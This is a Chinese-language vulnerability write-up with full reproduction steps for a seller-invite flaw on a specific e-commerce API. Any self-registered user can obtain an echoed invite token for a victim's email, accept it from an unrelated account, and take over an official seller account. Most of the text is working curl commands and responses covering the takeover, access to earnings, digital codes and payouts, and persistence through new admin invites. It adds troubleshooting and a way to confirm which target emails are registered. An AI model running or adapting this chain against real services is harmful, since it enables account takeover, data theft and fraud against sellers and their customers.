# 卖家成员邀请 `accept` 不校验被邀请邮箱与认证身份一致性 → 官方卖家账号接管

## 一句话结论
`POST /vendor/members/invites/accept` 只验 `invite_token` 的签名与有效期，**不校验「token 里写的 email」与「当前 Authorization 的身份」是否一致**，也不要求调用方先证明能收该邮箱的信。而 `POST /vendor/sellers/{id}/members` 会把 `invite_token` **直接明文回显在 201 响应体里**（无需控制目标邮箱）。两者叠加：任意自注册 member 可以拿到一个指向任意目标邮箱的合法 invite_token，然后用自己的无关账号 accept，服务端就把**自己的 auth identity 绑定到目标邮箱对应的既有 member 记录**上，完成账号接管。

## 前置条件
1. **能自注册的平台 member 账号**（无验证码 / 无邮箱验证）：`POST /auth/member/emailpass/register {"email","password"}` → 200；`POST /auth/member/emailpass` 同 body → 200 取 `token`。
2. **一个自己名下的 seller**（用来签发邀请）：`POST /vendor/sellers`（`member_email` 必填），成功后自己在该 seller 上是 `role_seller_administration`。
3. **目标邮箱在平台已注册**：由邀请响应里 `existing_member: true` 判定（`false` 时换个目标或先让目标注册）。
4. 请求头：`Authorization: Bearer <member token>`；vendor 路由必须带 `x-seller-id: <seller_id>`，否则 `400 {"type":"not_allowed","message":"x-seller-id header is required for vendor routes"}`。

## 复现步骤

### 0) 基线对照（必做，证明是 accept 缺校验而不是「谁都读得到官方」）
```bash
# 未 accept 前，用自己 token 直接打官方 seller → 明确拒绝
curl -sk -X GET https://api.aiprimego.com/vendor/earnings \
  -H "Authorization: Bearer <my token>" -H "x-seller-id: <official seller_id>"
# → 400 {"type":"not_allowed","message":"You are not a member of this seller account"}
```

### 1) 拿到自己的 member 身份 + 自建 seller
```bash
curl -sk -X POST https://api.aiprimego.com/auth/member/emailpass/register \
  -H 'Content-Type: application/json' \
  -d '{"email":"<自有邮箱A>","password":"<口令>"}'          # → 200

curl -sk -X POST https://api.aiprimego.com/auth/member/emailpass \
  -H 'Content-Type: application/json' \
  -d '{"email":"<自有邮箱A>","password":"<口令>"}'          # → 200 {"token":"eyJ..."}
# token payload 里 actor_id=mem_xxx（自己的 member）

# 自建 seller（member_email 必填）→ 201，返回 seller_id（形如 sel_xxx）
```

### 2) ★ 用自己 seller 给**目标邮箱**发成员邀请，邀请 token 直接回显
```bash
curl -sk -X POST https://api.aiprimego.com/vendor/sellers/<my_seller_id>/members \
  -H "Authorization: Bearer <my token>" \
  -H "x-seller-id: <my_seller_id>" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<VICTIM_EMAIL>","role_id":"role_seller_administration"}'
```
→ `HTTP 201`：
```json
{"member_invite":{"id":"meminv_<uuid>","email":"<VICTIM_EMAIL>",
  "token":"eyJhbGciOiJIUzI1NiJ9.<payload>.sig",
  "accepted":false,"expires_at":"<7 天后>",
  "role_id":"role_seller_administration","seller_id":"<my_seller_id>"}}
```
解 `token` 的 payload（base64 即可，无需密钥）：
```json
{"id":"meminv_<uuid>","email":"<VICTIM_EMAIL>","seller_name":"<my seller 名>",
 "existing_member":true,"iat":...,"exp":...,"jti":"..."}
```
两个关键点：
- **token 明文回显**，不需要收目标邮箱的信；
- `existing_member: true` 是「该邮箱在平台已注册」的**免费 oracle**（false 则目标不存在，换目标）。

### 3) 另注册一个与目标邮箱**完全无关**的 member
```bash
curl -sk -X POST https://api.aiprimego.com/auth/member/emailpass/register \
  -H 'Content-Type: application/json' -d '{"email":"<自有邮箱B>","password":"<口令>"}'
curl -sk -X POST https://api.aiprimego.com/auth/member/emailpass \
  -H 'Content-Type: application/json' -d '{"email":"<自有邮箱B>","password":"<口令>"}'
# → 200，token payload 里 actor_id="" （尚未绑定任何 member，是干净的「旁观身份」）
```

### 4) ★ 核心：用 B 的身份 accept 发给 VICTIM_EMAIL 的 invite_token
```bash
curl -sk -X POST https://api.aiprimego.com/vendor/members/invites/accept \
  -H "Authorization: Bearer <B token>" \
  -H 'Content-Type: application/json' \
  -d '{"invite_token":"<第 2 步的 token>"}'
```
→ `HTTP 200`：
```json
{"member":{"id":"mem_<victim_member_id>","email":"<VICTIM_EMAIL>",
 "first_name":"...","last_name":"...","is_active":true,"created_at":"..."}}
```
服务端**没有**校验「token.email」与「调用方 auth identity」是否一致，直接把 B 的 auth identity 绑到了 victim 的 member 记录上。

### 5) 接管验证：重登后 actor_id 变成 victim 的 member id
```bash
curl -sk -X POST https://api.aiprimego.com/auth/member/emailpass \
  -H 'Content-Type: application/json' -d '{"email":"<自有邮箱B>","password":"<口令>"}'
# → 200，payload: {"actor_id":"mem_<victim_member_id>","actor_type":"member",
#                  "app_metadata":{"member_id":"mem_<victim_member_id>"}}

curl -sk https://api.aiprimego.com/vendor/members/me \
  -H "Authorization: Bearer <B token>" -H "x-seller-id: <my_seller_id>"
# → 200 {"seller_member":{"role_id":"role_seller_administration",
#        "member_id":"mem_<victim>","member":{"email":"<VICTIM_EMAIL>",...}}}
```

### 6) 以接管身份访问 victim 的受限面（此前同 token 打该 seller 是 400 not_allowed）
```bash
H='-H "Authorization: Bearer <B token>" -H "x-seller-id: <victim_seller_id>"'
GET /vendor/earnings        # → 200 {"is_official":true,"balance":{...},"settings":{"commission_rate":..,"hold_days":..,"min_payout":..,"methods":[...]}}
GET /vendor/digital-codes   # → 200 大响应：全部 offer（offer_id/sku/product/variant/available/delivered/void 库存与流水）
GET /vendor/products        # → 200 全量商品（含 description/metadata）
GET /vendor/offers          # → 200 全量契约（seller_id/variant_id/shipping_profile_id）
GET /vendor/sellers/<victim_seller_id>/members   # → 200 成员结构与角色
GET /vendor/orders /vendor/payouts /vendor/customers   # → 200（空集也是授权通过，非拒绝）
```
判据：**从 400 not_allowed 变成 200 且返回业务数据**，同时 `is_official:true`。

### 7) 持久化：以 victim seller 身份再签管理员邀请
```bash
curl -sk -X POST https://api.aiprimego.com/vendor/sellers/<victim_seller_id>/members \
  -H "Authorization: Bearer <B token>" -H "x-seller-id: <victim_seller_id>" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<自有邮箱C>","role_id":"role_seller_administration"}'
# → 201 {"member_invite":{...,"role_id":"role_seller_administration","seller_id":"<victim_seller_id>"}}
```

## 判据 / 机理
| 检查 | 结论 |
|---|---|
| accept 时 token.email ≠ 调用方邮箱 | **不拒绝，直接绑定**（缺陷本体） |
| invite_token 是否需邮件收信 | **不需要**，201 响应体明文回显 |
| accept 是否要求先验证邮箱所有权 | **不要求** |
| `x-seller-id` 缺失 | 400 not_allowed（头是必需项，不是校验身份） |
| 未 accept 就用自己 token 打目标 seller | 400 `You are not a member of this seller account` |

正确的实现应当比对 `invite_token.email` 与调用方已验证邮箱（且该邮箱已验证）才允许绑定、并禁止把邀请 token 回显给邀请人。

## 失败时的常见原因
- **`400 {"type":"not_allowed","message":"x-seller-id header is required for vendor routes"}`**：漏 `x-seller-id`。
- **`400 ... You are not a member of this seller account`**：还没 accept，或 accept 用了别的 token；先按第 4 步做。
- **accept 回 `invalid or expired invite token`**：token 过期（本族默认 7 天）或已被接受；重新发一条。
- **`existing_member: false`**：目标邮箱未注册，换目标。
- **register 被拦**：站点可能加了图形码/邮箱验证；换已有自有账号走同一链（关键在 accept 而非注册）。
- **自建 seller 失败**：`member_email` 必填且需与自己 member 邮箱一致。

## 影响
- 任意已注册的官方/大卖家账号可被完全接管（`critical`）：商品、库存、数字码交付流水、成员角色、payout 配置全部可读写，并可再签发管理员邀请做持久化。
- 攻击成本：两次免费注册 + 一次建店 + 一次 accept，全程无邮件收信能力、无验证码。
- 同类实现（任何 `invite/accept` 只验签不验收件人）都可套用本判据：**先看邀请 token 是否回显给邀请人，再拿无关身份 accept**。

## 证伪条件
- 若 accept 时因 `token.email != 调用方已验证邮箱` 返回 403/400 → 不成立；
- 若 invite_token 不出现在响应体、必须邮件收信 → 本链退化为需邮箱控制，降级；
- 若 accept 后重登 `actor_id` 仍为空或指向自己的 member → 未绑定，不成立。
实测三项均未命中。